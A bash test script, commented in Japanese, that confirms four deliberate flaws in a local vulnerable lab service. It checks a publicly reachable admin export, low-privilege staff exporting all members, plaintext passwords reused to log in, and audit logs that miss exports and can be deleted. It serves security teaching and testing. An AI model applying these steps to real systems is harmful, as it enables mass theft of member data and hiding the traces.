#!/usr/bin/env bash
# main（脆弱性のある構成）で、管理システムの書き出し機能が悪用できる状態を4つの観点で再現する。
# 1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23240}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-member-admin-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# fetch <出力ファイル> <パス> [トークン] → HTTP 状態を標準出力へ。接続できなければ curl が失敗し、set -e で止まる
fetch() {
  local out="$1" path="$2" token="${3:-}"
  if [[ -n "$token" ]]; then
    curl -sS -m 5 -o "$out" -w '%{http_code}' -H "Authorization: Bearer ${token}" "${BASE_URL}${path}"
  else
    curl -sS -m 5 -o "$out" -w '%{http_code}' "${BASE_URL}${path}"
  fi
}

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_portal -t -A -v ON_ERROR_STOP=1 -c "$1"
}

echo "=== [0] Waiting for ${SERVICE_ID} (vulnerable-main) on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if [[ -n "$resp" ]]; then
    rc=0
    printf '%s' "$resp" | python3 -c '
import json, sys
try:
    d = json.load(sys.stdin)
except Exception:
    sys.exit(1)
if not isinstance(d, dict) or d.get("service") != "jusnity-member-admin-lab":
    sys.exit(1)
if d.get("variant") != "vulnerable-main":
    v = d.get("variant")
    sys.stderr.write(f"ERROR: expected variant=vulnerable-main on /ready, got {v!r}\n")
    sys.exit(2)
sys.exit(0 if d.get("members_seeded") == 6 else 1)
' || rc=$?
    if [[ "$rc" -eq 0 ]]; then
      ready_ok=1
      break
    elif [[ "$rc" -eq 2 ]]; then
      exit 1
    fi
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} (vulnerable-main) did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_logs="$(psql_q "SELECT count(*) FROM admin_audit_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "FAIL: could not read admin_audit_logs count (got: ${pre_logs})" >&2
  exit 1
fi

echo "=== [1] Layer 1: the admin console and export are reachable from the public entry (${PORT}) ==="
st_console="$(fetch "$TMP_DIR/console.html" "/admin/")"
st_pub_export="$(fetch "$TMP_DIR/pub_export.json" "/admin/api/members/export" "tok_staff_support_demo")"
if [[ "$st_console" != "200" ]] || ! grep -q 'id="lab-admin-console"' "$TMP_DIR/console.html"; then
  echo "FAIL: expected admin console on the public entry, got HTTP ${st_console}" >&2
  exit 1
fi
if [[ "$st_pub_export" != "200" ]]; then
  echo "FAIL: expected member export to be reachable on the public entry, got HTTP ${st_pub_export}" >&2
  exit 1
fi
echo "REPRODUCED Layer 1: /admin/ and /admin/api/members/export answer on the public entry ${PORT}."

echo "=== [2] Layer 2: low-privilege staff roles (support / auditor) can export every member ==="
st_auditor="$(fetch "$TMP_DIR/auditor_export.json" "/admin/api/members/export" "tok_staff_auditor_demo")"
st_noauth="$(fetch "$TMP_DIR/noauth_export.json" "/admin/api/members/export")"
python3 - "$TMP_DIR/pub_export.json" "$TMP_DIR/auditor_export.json" "$st_auditor" "$st_noauth" <<'PY'
import json, pathlib, sys

support = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
auditor = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
st_auditor, st_noauth = sys.argv[3], sys.argv[4]

if st_noauth != "401":
    sys.exit(f"FAIL: positive control - export without a token should be 401 on main, got {st_noauth}")
if st_auditor != "200":
    sys.exit(f"FAIL: expected auditor role to export on main, got HTTP {st_auditor}")
for label, obj in (("support", support), ("auditor", auditor)):
    items = obj.get("items") or []
    codes = [x.get("member_code") for x in items]
    if codes != ["M-1001", "M-1002", "M-1003", "M-1004", "M-1005", "M-1006"]:
        sys.exit(f"FAIL: {label} export expected 6 members, got {codes}")
    emails = [x.get("email") for x in items if x.get("email")]
    if len(emails) != 5 or "taro.yamada@example.invalid" not in emails:
        sys.exit(f"FAIL: {label} export expected 5 registered e-mail addresses, got {len(emails)}")
print("REPRODUCED Layer 2: support and auditor roles both exported 6 members (5 e-mail addresses); only 'no token' is refused (401).")
PY

echo "=== [3] Layer 3: passwords are stored and exported in plaintext ==="
db_pw_1001="$(psql_q "SELECT password FROM members WHERE member_code = 'M-1001';")"
db_pw_1002="$(psql_q "SELECT password FROM members WHERE member_code = 'M-1002';")"
if [[ "$db_pw_1001" != "demo-Sakura-2026" || "$db_pw_1002" != "demo-Sakura-2026" ]]; then
  echo "FAIL: expected plaintext passwords in members.password on main" >&2
  exit 1
fi
python3 - "$TMP_DIR/pub_export.json" <<'PY'
import json, pathlib, sys

items = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")).get("items") or []
by_code = {x.get("member_code"): x for x in items}
if (by_code.get("M-1001") or {}).get("password") != "demo-Sakura-2026":
    sys.exit("FAIL: expected the export to contain the plaintext password of M-1001")
if (by_code.get("M-1003") or {}).get("password") != "demo-Momiji-77":
    sys.exit("FAIL: expected the export to contain the plaintext password of M-1003")
print("REPRODUCED Layer 3: members.password is plaintext (M-1001 and M-1002 store the same string) and the export returns it as-is.")
PY
login_body='{"member_code":"M-1001","password":"demo-Sakura-2026"}'
st_login="$(curl -sS -m 5 -o "$TMP_DIR/login.json" -w '%{http_code}' -H 'Content-Type: application/json' -d "$login_body" "${BASE_URL}/api/login")"
if [[ "$st_login" != "200" ]]; then
  echo "FAIL: positive control - leaked plaintext password should log in on main, got HTTP ${st_login}" >&2
  exit 1
fi
echo "REPRODUCED Layer 3: the exported password logs in as M-1001 (HTTP 200)."

echo "=== [4] Layer 4: export operations leave no audit trail, and the app role can erase audit rows ==="
post_logs="$(psql_q "SELECT count(*) FROM admin_audit_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected no new admin_audit_logs rows on main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
tamper="$(docker compose exec -T api python3 - <<'PY'
import os, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    with conn.cursor() as cur:
        cur.execute("DELETE FROM admin_audit_logs")
    conn.rollback()
print("DELETE_ALLOWED")
PY
)"
if [[ "$tamper" != *"DELETE_ALLOWED"* ]]; then
  echo "FAIL: expected the app role to be able to DELETE admin_audit_logs on main (got: ${tamper})" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: 3 export calls added 0 audit rows (count=${post_logs}) and lab_app can DELETE admin_audit_logs."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
